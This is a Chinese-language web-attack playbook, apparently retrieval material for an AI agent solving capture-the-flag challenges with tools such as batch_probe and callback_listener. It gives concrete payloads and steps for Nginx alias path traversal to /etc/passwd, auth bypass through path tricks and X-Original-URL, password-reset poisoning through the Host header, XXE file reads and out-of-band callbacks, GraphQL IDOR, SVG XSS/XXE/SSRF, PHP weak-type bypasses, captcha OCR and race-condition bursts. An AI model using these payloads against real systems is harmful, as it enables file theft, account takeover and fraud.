# Web 框架解析差异与特殊协议兵器库（web_frameworks_and_parsers）

本手册供 `search_docs` 按需检索，覆盖 Nginx 解析差异、XML/SOAP/GraphQL/SVG 协议漏洞、PHP 弱类型、验证码与并发越权。每节自成完整闭环，可直接指导工具参数与测试顺序。

## Nginx off-by-slash 静态目录穿越（nginx off-by-slash alias traversal）
`alias` 未以 `/` 结尾时，`/static../` 可穿越到上级目录（Unlogic nginx 类）：探测 `GET /static../etc/passwd`、`/static../app.py`、编码变体 `%2e%2e`、双写 `..//`。确认 alias 配置差异后逐层上跳读配置/密钥/源码；命中即用 `code_inspect read_lines` 精读拿到的文件，Flag 常直接藏在源码注释或配置里。

## Nginx 路径规范化与头覆盖（nginx path normalization X-Original-URL）
前端鉴权只挡明文路径的场景：用 `..;/`（路径参数分号截断）、`/admin/.`、`/admin/..;/admin/`、大小写与尾部斜杠变体绕过 location 匹配；`X-Original-URL`/`X-Rewrite-URL` 头覆盖后端路由（`GET /x X-Original-URL: /admin`）。用 `batch_probe fuzz_payloads` 把上述变体一次并发测完对比状态码，命中 200 的管理接口直接打。

## Host 头注入与反代绕过（host header injection reverse proxy）
Host 头可控时测：密码重置链接投毒（`Host: evil` 使重置链接指向回调域名，配 `callback_listener` 收 token）、缓存投毒（`X-Forwarded-Host` 注入恶意 JS 源）、绝对 URL 重定向（`Host: internal` 探内网面板）。注意同时改 `X-Forwarded-Host`/`X-Forwarded-For` 变体，逐项观察响应差异。

## SOAP XXE 与 XML 实体（SOAP XXE XML entity injection）
SOAP 端点（`?wsdl` 探测）：信封标签闭合注入 XPath/XML 注入；XXE 用 `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>` 回显读文件，带外用 `<!ENTITY e SYSTEM "http://<回调>/x">` 配 `callback_listener`；`Content-Type: application/xml` 转换绕过 JSON-only 校验。盲 XXE 逐层试参数实体与 UTF-7 编码变体。

## GraphQL 内省与批量越权（GraphQL introspection alias batching）
`POST /graphql` 发 `{"query":"{__schema{types{name fields{name}}}}"}` 内省拿全模型；别名批量（多个同名字段合并绕过速率限制/只取第一条的校验）；参数越权（改 `id`/`userId` 枚举他人对象）；`__typename` 探测隐藏类型。用 `batch_probe` 或 `python_exec` 脚本化内省结果梳理后逐字段试 IDOR。

## SVG 上传注入（SVG upload script entity）
上传点允许 SVG 时：内嵌 `<script>` XSS（配 `callback_listener` 或 `browser_inspect` 验证 Bot）、XML 实体读文件（`<!ENTITY xxe SYSTEM "file:///etc/passwd">` 配合 `<text>&xxe;</text>` 回显）、外链 SSRF（`<image href="http://<回调>/">`）。与上传后缀/MIME/内容三层校验绕过顺序联动（见 web_patterns LFI 上传链）。

## WordPress PHP 弱类型与魔术（WordPress PHP weak type magic）
PHP 弱类型：`0e` MD5 科学计数碰撞（`240610708`/`QNKCDZO` 等）、数组传入绕过 `strcmp`/`md5`/`sha1`（`param[]=x`）、`json_decode` 后 `true == "任意串"` 布尔绕过。WordPress：插件枚举（`/wp-json/wp/v2/users` 用户名泄露、`xmlrpc.php` 爆破、`?rest_route=` 信息泄露）、常见插件已知 CVE 查 `search_docs`。综合用 `batch_probe fuzz_payloads` 批量试弱类型载荷。

## 简单图形验证码绕过与 OCR（captcha bypass OCR pytesseract）
先测逻辑缺陷：不传 captcha 参数、传空串、复用旧验证码（同一会话重放）、响应头/Cookie/HTML 注释泄露明文、验证码校验与业务解耦（改 `captcha=1` 布尔）。标准图片验证码：`python_exec` 用 `PIL` 灰度+二值化预处理后 `pytesseract.image_to_string` OCR 识别并自动提交（脚本 `save_name` 复用）；干扰线多的先降噪再识别。

## 多用户越权与并发竞态（IDOR auth_sessions race_burst TOCTOU race condition）
用 `auth_sessions` 建 `user1`/`user2` 双罐：所有对象 ID/订单号/账户地址交叉重放测水平越权；试 `X-User-Id`/`role`/`is_admin` 头与参数测垂直越权。竞态用 `batch_probe(action="race_burst", burst=20, session_name="user1")` 瞬时并发打余额扣减/优惠券核销/管理员审批（Trading Platform/Pay me Back 类），观察状态分布里非 200 或长度差异组（响应聚类会标出异常组）。
